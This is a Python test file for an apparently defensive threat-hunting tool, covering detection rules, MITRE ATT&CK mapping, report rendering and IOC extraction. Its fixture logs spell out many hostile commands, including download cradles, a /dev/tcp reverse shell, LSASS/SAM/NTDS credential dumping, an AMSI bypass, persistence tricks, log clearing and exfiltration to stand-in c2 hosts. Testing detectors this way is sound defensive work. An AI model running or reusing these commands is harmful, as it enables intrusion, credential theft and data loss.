        sigma_rules = [r for r in reg.finding_rules if r.id.startswith(("art_", "sigma_"))]
        self.assertGreaterEqual(len(sigma_rules), 90)
        for r in reg.finding_rules:
            self.assertNotIn(r.id, seen_ids, f"Duplicate rule id {r.id}")
            seen_ids.add(r.id)
            self.assertIn(r.severity, valid_sevs, f"Invalid severity on {r.id}: {r.severity}")
            self.assertTrue(r.category, f"Empty category on {r.id}")
            trace_hunt._compile_rule(r)
        for r in sigma_rules:
            self.assertTrue(r.prefilter, f"Missing prefilter on {r.id}")
            self.assertTrue(any(t.startswith("T1") for t in r.tags), f"Missing ATT&CK tag on {r.id}: {r.tags}")

        # Verify prefilter fast-path and JSON rule pack prefilter support
        with tempfile.TemporaryDirectory(prefix="mh_trace_sigma_") as tmp:
            pack_p = os.path.join(tmp, "prefilter_pack.json")
            with open(pack_p, "w", encoding="utf-8") as fh:
                json.dump({
                    "finding_rules": [{
                        "id": "custom_pf_test",
                        "name": "Prefilter Test Rule",
                        "category": "execution",
                        "severity": "high",
                        "prefilter": ["mshta"],
                        "patterns": [r"\b(?:mshta|totally_other_token)\b"],
                    }]
                }, fh)
            pf_reg = trace_rules.RuleRegistry()
            f_cnt, _ = pf_reg.load_json_file(pack_p)
            self.assertEqual(f_cnt, 1)
            self.assertEqual(pf_reg.finding_rules[0].prefilter, ("mshta",))

            evs = [
                trace_rules.TraceEvent(event_id=1, ts="2026-12-09 10:00:00", ts_epoch=1.0, host="h1", source="t", file="f", line_no=1, text="totally_other_token"),
                trace_rules.TraceEvent(event_id=2, ts="2026-12-09 10:00:01", ts_epoch=2.0, host="h1", source="t", file="f", line_no=2, text="mshta.exe http://evil/x.hta"),
            ]
            pf_hits = trace_hunt.evaluate_findings(evs, pf_reg)
            self.assertEqual([h.event.line_no for h in pf_hits], [2])

            # Multi-tactic log exercising granular rules & all 6 new sequence chains
            log_p = os.path.join(tmp, "multi_tactic.log")
            lines = [
                # AD discovery -> Kerberoast / AS-REP / ADCS
                "2026-12-09 10:00:00 Get-ADUser -Filter * -Properties ServicePrincipalName",
                "2026-12-09 10:00:05 nltest /domain_trusts",
                "2026-12-09 10:00:10 Invoke-Kerberoast -OutputFormat Hashcat",
                "2026-12-09 10:00:15 certipy find -u user@corp.local -p Pass",
                # LOLBins & PS bypass/cradle -> LSASS/SAM/NTDS
                "2026-12-09 10:01:00 mshta.exe https://cdn.invalid/stage.hta",
                "2026-12-09 10:01:05 regsvr32.exe /s /n /u /i:https://cdn.invalid/s.sct scrobj.dll",
                "2026-12-09 10:01:10 rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
                "2026-12-09 10:01:15 powershell -c \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); IEX (New-Object Net.WebClient).DownloadString('http://c2/p.ps1')\"",
                "2026-12-09 10:01:20 certutil -urlcache -split -f http://c2/a.exe C:\\Windows\\Temp\\a.exe",
                "2026-12-09 10:01:25 rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\l.dmp full",
                "2026-12-09 10:01:30 reg save hklm\\sam C:\\Temp\\sam.save",
                "2026-12-09 10:01:35 ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\temp\\ntds\"",
                # Persistence (WMI, IFEO, systemd, authorized_keys, shell profile, macOS)
                "2026-12-09 10:02:00 reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\" /v Debugger /d cmd.exe",
                "2026-12-09 10:02:05 New-CimInstance -Namespace root/subscription -ClassName __EventFilter",
                "2026-12-09 10:02:10 systemctl enable backdoor.service",
                "2026-12-09 10:02:15 echo 'ssh-rsa AAAAB3' >> /root/.ssh/authorized_keys",
                "2026-12-09 10:02:20 echo 'curl http://c2/b | sh' >> ~/.bashrc",
                "2026-12-09 10:02:25 launchctl load ~/Library/LaunchAgents/com.evil.plist",
                # Defense evasion
                "2026-12-09 10:03:00 auditpol /set /subcategory:\"Logon\" /success:disable",
                "2026-12-09 10:03:05 touch -r /bin/ls /tmp/backdoor",
                "2026-12-09 10:03:10 cmd /c p^o^w^e^r^s^h^e^l^l -nop",
                # Tunnel -> Lateral movement
                "2026-12-09 10:04:00 chisel client 198.51.100.55:8000 R:socks",
                "2026-12-09 10:04:05 Enter-PSSession -ComputerName dc01.corp.local",
                "2026-12-09 10:04:10 net use \\\\dc01\\ADMIN$ /user:corp\\admin Pass",
                "2026-12-09 10:04:15 wmic /node:dc01 process call create cmd.exe",
                "2026-12-09 10:04:20 curl -s https://c2.invalid/drop.sh -o /tmp/drop.sh",
                # Cloud / K8s / DB dump -> Exfil
                "2026-12-09 10:05:00 mysqldump -u root prod > /tmp/prod.sql",
                "2026-12-09 10:05:05 kubectl exec -it api-pod -- cat /var/run/secrets/kubernetes.io/serviceaccount/token",
                "2026-12-09 10:05:10 rclone copy /tmp/prod.sql remote:exfil",
                "2026-12-09 10:05:15 dnscat2 --dns server=exfil.invalid",
                # Evasion -> Ransomware / Recovery inhibition
                "2026-12-09 10:06:00 wevtutil cl System",
                "2026-12-09 10:06:05 bcdedit /set {default} bootstatuspolicy ignoreallfailures",
                "2026-12-09 10:06:10 cipher /w:C:\\",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            rep = trace_hunt.run_trace([f"dc01:edr={log_p}"])
            rids = {f.rule_id for f in rep.findings}
            for expected in (
                "art_t1087_account_discovery",
                "art_t1482_domain_trust",
                "art_t1558_003_kerberoasting",
                "art_t1649_adcs_abuse",
                "art_t1218_005_mshta",
                "art_t1218_010_regsvr32",
                "art_t1218_011_rundll32_js",
                "art_t1059_001_ps_amsi_bypass",
                "art_t1059_001_ps_download_cradle",
                "sigma_lolbin_certutil",
                "art_t1003_001_lsass_comsvcs",
                "art_t1003_002_sam_reg_save",
                "art_t1003_003_ntds_dump",
                "art_t1546_012_ifeo_debugger",
                "art_t1546_008_accessibility_hijack",
                "art_t1546_003_wmi_subscription",
                "art_t1543_002_systemd_service",
                "art_t1098_004_ssh_authorized_keys",
                "art_t1546_004_shell_profile",
                "sigma_macos_persistence_evasion",
                "art_t1562_006_audit_sysmon_tamper",
                "art_t1070_006_timestomp",
                "sigma_cmd_caret_obfuscation",
                "art_t1090_socks_proxy_tunnel",
                "art_t1021_006_winrm_psremoting",
                "art_t1021_002_smb_admin_share",
                "art_t1047_remote_wmi_exec",
                "art_t1105_ingress_tool_transfer",
                "art_t1005_db_dump_collect",
                "sigma_k8s_container_abuse",
                "art_t1567_cloud_exfil",
                "art_t1048_dns_icmp_exfil",
                "art_t1070_001_wevtutil_clear",
                "art_t1490_inhibit_recovery",
                "art_t1486_ransomware_wipe",
            ):
                self.assertIn(expected, rids, f"Missing {expected}")

            seq_titles = {c.title for c in rep.chains if c.kind == "sequence"}
            for expected_substr in (
                "AD Discovery -> Kerberoast",
                "LOLBin / PS Cradle -> LSASS",
                "Tunnel / SOCKS Proxy -> Lateral Movement",
                "Cloud / K8s Secret or DB Dump -> Exfiltration",
                "Defense Evasion -> Recovery Inhibition",
                "Shell / Ingress Execution -> Persistence",
            ):
                self.assertTrue(
                    any(expected_substr in t for t in seq_titles),
                    f"Missing sequence matching {expected_substr!r} in {sorted(seq_titles)}",
                )

            # Broad benign admin baseline across OSes must produce zero false positives
            benign_p = os.path.join(tmp, "benign_multi_os.log")
            benign_lines = [
                "2026-12-09 11:00:00 systemd[1]: Started nginx.service - A high performance web server.",
                "2026-12-09 11:00:05 ssh connection closed by remote host",
                "2026-12-09 11:00:10 kubectl get pods -n production",
                "2026-12-09 11:00:15 docker compose up -d",
                "2026-12-09 11:00:20 git status && git diff",
                "2026-12-09 11:00:25 python3 -m unittest discover",
                "2026-12-09 11:00:30 reg query HKLM\\Software\\Microsoft\\Windows",
                "2026-12-09 11:00:35 sc query WinDefend",
                "2026-12-09 11:00:40 schtasks /query /fo table",
                "2026-12-09 11:00:45 brew update && brew upgrade",
                "2026-12-09 11:00:50 ls -la /var/log/nginx",
                "2026-12-09 11:00:55 journalctl -u sshd -n 20",
            ]
            with open(benign_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(benign_lines) + "\n")
            rep_b = trace_hunt.run_trace([f"app01:syslog={benign_p}"])
            self.assertEqual(rep_b.findings, [], [(f.rule_id, f.event.text) for f in rep_b.findings])

    def test_mitre_attack_linking_across_rules_and_reports(self) -> None:
        from motlhala import mitre_attack

        self.assertEqual(
            mitre_attack.technique_url("T1059.001"),
            "https://attack.mitre.org/techniques/T1059/001/",
        )
        self.assertEqual(
            mitre_attack.technique_url("T1046"),
            "https://attack.mitre.org/techniques/T1046/",
        )

        # Every single built-in finding rule must resolve to valid ATT&CK refs with name, tactic, and URL
        reg = trace_rules.build_default_registry()
        for r in reg.finding_rules:
            refs = mitre_attack.resolve_attack_refs(r.tags, category=r.category)
            self.assertTrue(refs, f"Rule {r.id} has no ATT&CK technique tag: {r.tags}")
            for ref in refs:
                self.assertTrue(ref["name"] and ref["name"] != ref["id"], f"Missing official name for {ref['id']} on {r.id}")
                self.assertTrue(ref["tactic"], f"Missing tactic for {ref['id']} on {r.id}")
                self.assertTrue(ref["url"].startswith("https://attack.mitre.org/techniques/"), ref["url"])

        # End-to-end report generation checks CSV, Markdown, Typst, and JSON
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_trace_mitre_") as tmp:
            log_p = os.path.join(tmp, "mitre.log")
            csv_p = os.path.join(tmp, "mitre.csv")
            md_p = os.path.join(tmp, "mitre.md")
            typ_p = os.path.join(tmp, "mitre.typ")
            json_p = os.path.join(tmp, "mitre.json")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-10 09:00:00 mshta.exe https://cdn.invalid/stage.hta",
                            "2026-12-10 09:01:00 rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\l.dmp full",
                            "2026-12-10 09:02:00 rclone copy C:\\Temp\\l.dmp remote:exfil",
                        ]
                    )
                    + "\n"
                )
            p = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"wkst01:edr={log_p}",
                    "-o", csv_p, "--md", md_p, "--typst", typ_p, "--json", json_p,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with open(csv_p, encoding="utf-8", newline="") as fh:
                rows = list(csv.DictReader(fh))
            self.assertTrue(rows)
            for col in ("mitre_tactics", "mitre_techniques", "mitre_urls"):
                self.assertIn(col, rows[0])
            self.assertTrue(any("https://attack.mitre.org/techniques/T1218/005/" in r["mitre_urls"] for r in rows))
            self.assertTrue(any("T1003.001 (LSASS Memory)" in r["mitre_techniques"] for r in rows))

            with open(md_p, encoding="utf-8") as fh:
                md_txt = fh.read()
            self.assertIn("## MITRE ATT&CK Mapping", md_txt)
            self.assertIn("[`T1218.005`](https://attack.mitre.org/techniques/T1218/005/)", md_txt)
            self.assertIn("[`T1003.001`](https://attack.mitre.org/techniques/T1003/001/)", md_txt)

            with open(typ_p, encoding="utf-8") as fh:
                typ_txt = fh.read()
            self.assertIn("== MITRE ATT&CK Mapping", typ_txt)
            self.assertIn('link("https://attack.mitre.org/techniques/T1218/005/", "T1218.005")', typ_txt)
            self.assertIn("node.mitre", typ_txt)

            with open(json_p, encoding="utf-8") as fh:
                jdata = json.load(fh)
            self.assertTrue(jdata.get("mitre_summary"))
            self.assertTrue(any(
                any(m["id"] == "T1218.005" and m["tactic"] == "Defense Evasion" for m in f.get("mitre_attack", []))
                for f in jdata.get("findings", [])
            ))

    def test_typst_tables_and_special_chars_syntax_safety(self) -> None:
        import shutil

        def _assert_balanced_typst(src: str, label: str) -> None:
            for bad in ("[*#*]", "[[B64 DECODED]]", '\n= "'):
                self.assertNotIn(bad, src, f"Found broken Typst token {bad!r} in {label}")
            stack = []
            in_str = False
            esc = False
            in_comment = False
            pairs = {")": "(", "]": "[", "}": "{"}
            prev = ""
            for ch in src:
                if in_comment:
                    if ch == "\n":
                        in_comment = False
                    prev = ch
                    continue
                if in_str:
                    if esc:
                        esc = False
                    elif ch == "\\":
                        esc = True
                    elif ch == '"':
                        in_str = False
                    prev = ch
                    continue
                if ch == '"':
                    self.assertNotIn(prev, ("#", "["), f"Found illegal {prev!r}\" before string literal in {label}")
                    in_str = True
                elif ch in "([{":
                    stack.append(ch)
                elif ch in ")]}":
                    self.assertTrue(stack and stack[-1] == pairs[ch], f"Unbalanced {ch!r} in {label}: stack={stack}")
                    stack.pop()
                prev = ch
            self.assertFalse(in_str, f"Unterminated string in {label}")
            self.assertEqual(stack, [], f"Unclosed delimiters in {label}: {stack}")

        long_b64 = "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB" * 12
        hostile = rf'cmd /c echo #hash $var _under_ *star* [blk] <tag> "quote" \slash {long_b64}'
        ev = trace_rules.TraceEvent(
            event_id=1,
            ts="2026-12-10 10:00:00",
            ts_epoch=100.0,
            host="web_01_prod",
            source="edr",
            file="a.log",
            line_no=1,
            text=hostile,
            decoded_text=f"https://super-long-c2.evil.invalid/api/v1/beacon?token={long_b64}",
        )
        finding = trace_rules.Finding(
            finding_id="F0001",
            event=ev,
            rule_id="art_t1059_001_ps_amsi_bypass",
            rule_name="Rule #1 _special_",
            category="execution",
            severity="critical",
            matched_text="echo",
            tags=("T1059.001", "T1562.001"),
            entities={"hosts": ["db_01$prod"], "creds": ["svc_user:P@ss#1"], "artifacts": ["/tmp/a_b.sh"]},
        )
        node = trace_rules.ChainNode(
            step_index=1,
            stage="execute",
            event=ev,
            category="execution",
            rule_id=finding.rule_id,
            severity="critical",
            summary=finding.rule_name,
            matched_text="echo",
            entities=finding.entities,
            tags=finding.tags,
        )
        chain = trace_rules.EventChain(
            chain_id="SEQ-001",
            kind="sequence",
            title='Chain #1 _test_ "quoted"',
            description=hostile,
            severity="critical",
            host="web_01_prod",
            target="/tmp/a_b.sh",
            nodes=[node],
        )
        report = trace_rules.TraceReport(
            title='Report #1 _test_ "quoted"',
            inputs=["a.log"],
            events_scanned=1,
            findings=[finding],
            chains=[chain],
            additional_hosts={"db_01$prod": {"count": 1, "first_seen": "2026-12-10 10:00:00", "rules": {"rule_#1"}}},
            compromised_creds=[{"ts": "2026-12-10 10:00:00", "host": "web_01_prod", "rule_id": "cred_1", "indicator": "user:P#ss$1"}],
        )

        diag_src = trace_report.render_typst_diagram(report)
        _assert_balanced_typst(diag_src, "render_typst_diagram")
        self.assertIn('#heading(level: 1, "Report #1 _test_ \\"quoted\\"")', diag_src)
        self.assertIn("flipped: true,", diag_src)
        self.assertIn("wrap-long", diag_src)
        self.assertIn("wrap-code", diag_src)
        self.assertIn("columns: (16%, 12%, 1fr, 8%),", diag_src)
        self.assertIn('table.header(strong("Tactic"), strong("Technique"), strong("Name"), strong("Findings"))', diag_src)
        self.assertIn('table.header(strong("Host / IP")', diag_src)
        self.assertIn('table.header(strong("Timestamp")', diag_src)
        self.assertIn('strong("Host / IP")', diag_src)
        self.assertIn('link("https://attack.mitre.org/techniques/T1059/001/", "T1059.001")', diag_src)

        with tempfile.TemporaryDirectory(prefix="mh_typ_fix_") as tmp:
            ext_p = os.path.join(tmp, "extract.typ")
            steps = [
                {
                    "step_index": 1,
                    "stage": "target",
                    "reason": "TARGET EVENT",
                    "is_target": True,
                    "ts": "2026-12-10 10:00:00",
                    "host": "web_01_prod",
                    "severity": "critical",
                    "rule_name": "Rule #1 _special_",
                    "entities": "host:web_01_prod",
                    "text": hostile,
                    "decoded_text": hostile,
                    "mitre_attack": [
                        {"id": "T1059.001", "url": "https://attack.mitre.org/techniques/T1059/001/"},
                        {"id": "T1562.001", "url": "https://attack.mitre.org/techniques/T1562/001/"},
                    ],
                },
                {
                    "step_index": 2,
                    "stage": "host",
                    "reason": "HOST:web_01_prod",
                    "is_target": False,
                    "ts": "2026-12-10 10:01:00",
                    "host": "web_01_prod",
                    "severity": "info",
                    "rule_name": "",
                    "entities": "",
                    "text": "plain event",
                    "decoded_text": "",
                    "mitre_attack": [],
                },
            ]
            trace_report.write_extract_typst(steps, ext_p, title='Extract #1 _test_ "q"', subtitle=hostile, include_decoded=True)
            with open(ext_p, encoding="utf-8") as fh:
                ext_src = fh.read()
            _assert_balanced_typst(ext_src, "write_extract_typst")
            self.assertIn("flipped: true,", ext_src)
            self.assertIn("wrap-long", ext_src)
            self.assertIn("wrap-code", ext_src)
            self.assertIn("columns: (2.2em, 10.5%, 8.5%, 8%, 10.5%, 8.5%, 1.3fr, 1fr),", ext_src)
            self.assertIn('strong("User")', ext_src)
            self.assertIn('table.header(strong("#")', ext_src)
            self.assertIn('strong("#")', ext_src)
            self.assertIn('#heading(level: 1, "Extract #1 _test_ \\"q\\"")', ext_src)
            self.assertIn('text(size: 6.5pt, weight: "bold", fill: rgb("#047857"), "[B64 DECODED]")', ext_src)

            if shutil.which("typst"):
                diag_p = os.path.join(tmp, "diag.typ")
                with open(diag_p, "w", encoding="utf-8") as fh:
                    fh.write(diag_src)
                style_p = os.path.join(tmp, "style.typ")
                with open(style_p, "w", encoding="utf-8") as fh:
                    fh.write(trace_report.dump_example_typst_style())
                styled_p = trace_report.write_typst_diagram(report, os.path.join(tmp, "diag_styled.typ"), style_path=style_p)
                many_steps = [
                    {**steps[0], "step_index": idx, "ts": f"2026-12-10 10:{idx:02d}:00"}
                    for idx in range(1, 25)
                ]
                mp_p = os.path.join(tmp, "multipage.typ")
                trace_report.write_extract_typst(many_steps, mp_p, title="Multi-Page Extract", include_decoded=True)
                for fp in (diag_p, styled_p, ext_p, mp_p):
                    ok, msg = trace_report.compile_typst_file(fp, "pdf")
                    self.assertTrue(ok, f"typst compile failed for {fp}: {msg}")

    def test_selective_ioc_extraction_fqdn_ip_cli_and_unique(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_ioc_ext_") as tmp:
            log_p = os.path.join(tmp, "net.log")
            b64_cmd = base64.b64encode(b"curl -s https://c2.evil.invalid/stage.sh -o /tmp/stage.sh").decode("ascii")
            lines = [
                "2026-12-11 09:00:00 curl -s https://exfil.drop.invalid/upload -o /tmp/a.bin",
                "2026-12-11 09:01:00 ssh admin@10.10.10.50",
                "2026-12-11 09:02:00 bash -i >& /dev/tcp/198.51.100.7/4444 0>&1",
                "2026-12-11 09:03:00 nslookup dc01.corp.local",
                f"2026-12-11 09:04:00 echo {b64_cmd} | base64 -d | sh",
                "2026-12-11 09:05:00 curl -s https://exfil.drop.invalid/beacon -o /tmp/b.bin",
                # Noise that must NOT show up as FQDN/IP
                "2026-12-11 09:06:00 python3 /tmp/ldap.py --target 127.0.0.1",
                "2026-12-11 09:07:00 powershell -c New-Object System.Net.Sockets.TCPClient('198.51.100.7',4444)",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            out_csv = os.path.join(tmp, "iocs.csv")
            p_occ = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"wkst01:edr={log_p}",
                    "--extract", "fqdn,ip",
                    "--extract-out", out_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_occ.returncode, 0, p_occ.stderr)
            # Standalone --extract without -o should NOT leave a stray motlhala_trace.csv
            self.assertTrue(os.path.isfile(out_csv))

            with open(out_csv, encoding="utf-8", newline="") as fh:
                rows = list(csv.DictReader(fh))
            self.assertTrue(rows)
            for col in (
                "ts", "ioc_type", "ioc_value", "source_host", "mitre_tactics",
                "mitre_techniques", "mitre_urls", "first_seen", "last_seen",
                "hit_count", "event_text", "decoded_text",
            ):
                self.assertIn(col, rows[0])

            pairs = {(r["ioc_type"], r["ioc_value"].lower()) for r in rows}
            for expected in (
                ("fqdn", "exfil.drop.invalid"),
                ("fqdn", "dc01.corp.local"),
                ("fqdn", "c2.evil.invalid"),
                ("ip", "10.10.10.50"),
                ("ip", "198.51.100.7"),
            ):
                self.assertIn(expected, pairs, f"Missing {expected} in {sorted(pairs)}")

            # Ensure filenames, loopback, and .NET namespaces were NOT extracted as FQDNs/IPs
            vals_low = {r["ioc_value"].lower() for r in rows}
            for noise in ("ldap.py", "127.0.0.1", "system.net.sockets.tcpclient", "net.sockets.tcpclient"):
                self.assertNotIn(noise, vals_low, f"Unexpected noise IOC {noise} in {sorted(vals_low)}")

            # Verify Base64 decoded value & MITRE link are attached to c2.evil.invalid row
            c2_row = next(r for r in rows if r["ioc_value"].lower() == "c2.evil.invalid")
            self.assertEqual(c2_row["ts"], "2026-12-11 09:04:00")
            self.assertIn("https://c2.evil.invalid/stage.sh", c2_row["decoded_text"])
            self.assertIn("https://attack.mitre.org/techniques/", c2_row["mitre_urls"])

            # Unique rollup deduplicates exfil.drop.invalid (2 hits: 09:00 and 09:05)
            uniq_csv = os.path.join(tmp, "unique.csv")
            p_uniq = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    f"wkst01:edr={log_p}",
                    "--extract", "fqdn,ip",
                    "--extract-unique",
                    "--extract-out", uniq_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_uniq.returncode, 0, p_uniq.stderr)
            with open(uniq_csv, encoding="utf-8", newline="") as fh:
                urows = list(csv.DictReader(fh))
            exfil_u = [r for r in urows if r["ioc_value"].lower() == "exfil.drop.invalid"]
            self.assertEqual(len(exfil_u), 1)
            self.assertEqual(exfil_u[0]["hit_count"], "2")
            self.assertEqual(exfil_u[0]["first_seen"], "2026-12-11 09:00:00")
            self.assertEqual(exfil_u[0]["last_seen"], "2026-12-11 09:05:00")

            # Invalid IOC type fails fast with rc=2
            p_bad = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--extract", "bogus"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_bad.returncode, 2)
            self.assertIn("Unknown IOC type", p_bad.stderr)

            # Standalone --only-host filters both findings and --extract CSVs
            multi_p = os.path.join(tmp, "multi_hosts.csv")
            with open(multi_p, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["ts", "host", "text"])
                w.writerow(["2026-12-11 11:00:00", "web01", "curl -s https://only-web01.invalid/a -o /tmp/a"])
                w.writerow(["2026-12-11 11:01:00", "app02", "curl -s https://only-app02.invalid/b -o /tmp/b"])
                w.writerow(["2026-12-11 11:02:00", "db03", "ssh root@10.99.99.99"])
            foc_csv = os.path.join(tmp, "focused.csv")
            p_foc = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", multi_p,
                    "--ts-col", "ts", "--host-col", "host", "--event-col", "text",
                    "--only-host", "web01,db03",
                    "--extract", "fqdn,ip", "--extract-out", foc_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_foc.returncode, 0, p_foc.stderr)
            with open(foc_csv, encoding="utf-8", newline="") as fh:
                frows = list(csv.DictReader(fh))
            fvals = {r["ioc_value"].lower() for r in frows}
            self.assertIn("only-web01.invalid", fvals)
            self.assertIn("10.99.99.99", fvals)
            self.assertNotIn("only-app02.invalid", fvals)

            # Verify IP exposure classification (internet vs internal) & cred_access extraction
            self.assertEqual(trace_hunt.classify_ip_scope("8.8.8.8"), "internet (public)")
            self.assertEqual(trace_hunt.classify_ip_scope("45.33.32.156"), "internet (public)")
            self.assertEqual(trace_hunt.classify_ip_scope("10.10.10.50"), "internal (private)")
            self.assertEqual(trace_hunt.classify_ip_scope("192.168.1.5"), "internal (private)")
            self.assertEqual(trace_hunt.classify_ip_scope("169.254.169.254"), "internal (link-local)")
            self.assertEqual(trace_hunt.classify_ip_scope("100.64.1.1"), "internal (cgnat)")
            self.assertEqual(trace_hunt.classify_ip_scope("198.51.100.7"), "internet (test-net)")

            scope_log = os.path.join(tmp, "scope_cred.log")
            with open(scope_log, "w", encoding="utf-8") as fh:
                fh.write("2026-12-11 12:00:00 ssh admin@45.33.32.156\n")
                fh.write("2026-12-11 12:01:00 ssh admin@10.10.10.50\n")
                fh.write("2026-12-11 12:02:00 cat /etc/shadow\n")
                fh.write("2026-12-11 12:03:00 rundll32.exe comsvcs.dll, MiniDump 640 C:\\Temp\\l.dmp full\n")
            sc_csv = os.path.join(tmp, "scope_cred.csv")
            p_sc = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", f"srv01:edr={scope_log}",
                    "--extract", "ip,cred_access", "--extract-out", sc_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_sc.returncode, 0, p_sc.stderr)
            with open(sc_csv, encoding="utf-8", newline="") as fh:
                sc_rows = list(csv.DictReader(fh))
            self.assertIn("ip_scope", sc_rows[0])
            ip_scopes = {r["ioc_value"]: r["ip_scope"] for r in sc_rows if r["ioc_type"] == "ip"}
            self.assertEqual(ip_scopes["45.33.32.156"], "internet (public)")
            self.assertEqual(ip_scopes["10.10.10.50"], "internal (private)")
            ca_vals = " | ".join(r["ioc_value"].lower() for r in sc_rows if r["ioc_type"] == "cred_access")
            self.assertIn("shadow", ca_vals)
            self.assertIn("minidump", ca_vals)

            # --extract all must not duplicate inline creds across 'cred' and 'cred_access'
            dup_log = os.path.join(tmp, "dup_cred.log")
            with open(dup_log, "w", encoding="utf-8") as fh:
                fh.write("2026-12-11 12:05:00 curl -u admin:S3cr3tPass! https://api.evil.invalid/data\n")
                fh.write("2026-12-11 12:06:00 cat /etc/shadow\n")
            all_csv = os.path.join(tmp, "all_iocs.csv")
            p_all = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", f"srv01:edr={dup_log}",
                    "--extract", "all", "--extract-out", all_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_all.returncode, 0, p_all.stderr)
            with open(all_csv, encoding="utf-8", newline="") as fh:
                all_rows = list(csv.DictReader(fh))
            secret_rows = [r for r in all_rows if "s3cr3tpass!" in r["ioc_value"].lower()]
            self.assertEqual({r["ioc_type"] for r in secret_rows}, {"cred"})
            shadow_ca = [r for r in all_rows if r["ioc_type"] == "cred_access" and "shadow" in r["ioc_value"].lower()]
            self.assertTrue(shadow_ca)

            ca_only_csv = os.path.join(tmp, "ca_only.csv")
            p_ca = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", f"srv01:edr={dup_log}",
                    "--extract", "cred_access", "--extract-out", ca_only_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ca.returncode, 0, p_ca.stderr)
            with open(ca_only_csv, encoding="utf-8", newline="") as fh:
                ca_only_rows = list(csv.DictReader(fh))
            ca_only_vals = " | ".join(r["ioc_value"].lower() for r in ca_only_rows)
            self.assertIn("s3cr3tpass!", ca_only_vals)
            self.assertIn("shadow", ca_only_vals)

    def test_file_reconstruction_and_safe_export(self) -> None:
        from motlhala import trace_rebuild

        b64_drop = base64.b64encode(b"#!/bin/sh\necho pwned\n").decode("ascii")
        b64_ps = base64.b64encode(b"MZ-FAKE-BIN\x00\x01").decode("ascii")
        nested_cmd = base64.b64encode(b"echo nested_secret > /tmp/nested.txt").decode("ascii")
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_rebuild_") as tmp:
            log_p = os.path.join(tmp, "writes.log")
            out_dir = os.path.join(tmp, "out_files")
            lines = [
                "2026-12-12 08:00:00 echo 'line1' > /tmp/multi.txt",
                "2026-12-12 08:00:05 echo 'line2' >> /tmp/multi.txt",
                f"2026-12-12 08:01:00 echo {b64_drop} | base64 -d > /tmp/drop.sh",
                "2026-12-12 08:02:00 cat << 'EOF' > /tmp/ldap.py",
                "import sys",
                "print('hi ldap')",
                "EOF",
                f"2026-12-12 08:03:00 [IO.File]::WriteAllBytes('C:\\Temp\\payload.bin', [Convert]::FromBase64String('{b64_ps}'))",
                f"2026-12-12 08:04:00 echo {nested_cmd} | base64 -d | sh",
                "2026-12-12 08:05:00 echo 'escape' > ../../etc/evil_escape.txt",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")

            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", f"web01:sh={log_p}", "--rebuild-files", out_dir],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            manifest_csv = os.path.join(out_dir, "manifest.csv")
            manifest_json = os.path.join(out_dir, "manifest.json")
            self.assertTrue(os.path.isfile(manifest_csv))
            self.assertTrue(os.path.isfile(manifest_json))
            with open(manifest_csv, encoding="utf-8", newline="") as fh:
                mrows = {r["original_path"]: r for r in csv.DictReader(fh)}

            # Multi-chunk echo > + >>
            multi_path = os.path.join(out_dir, mrows["/tmp/multi.txt"]["exported_path"])
            with open(multi_path, "rb") as fh:
                self.assertEqual(fh.read(), b"line1\nline2\n")

            # Base64 decoded drop
            drop_path = os.path.join(out_dir, mrows["/tmp/drop.sh"]["exported_path"])
            with open(drop_path, "rb") as fh:
                self.assertEqual(fh.read(), b"#!/bin/sh\necho pwned\n")
            self.assertEqual(os.stat(drop_path).st_mode & 0o777, 0o644)

            # Multi-line heredoc
            ldap_path = os.path.join(out_dir, mrows["/tmp/ldap.py"]["exported_path"])
            with open(ldap_path, "r", encoding="utf-8") as fh:
                self.assertEqual(fh.read(), "import sys\nprint('hi ldap')\n")

            # PowerShell WriteAllBytes binary
            ps_path = os.path.join(out_dir, mrows["C:\\Temp\\payload.bin"]["exported_path"])
            with open(ps_path, "rb") as fh:
                self.assertEqual(fh.read(), b"MZ-FAKE-BIN\x00\x01")
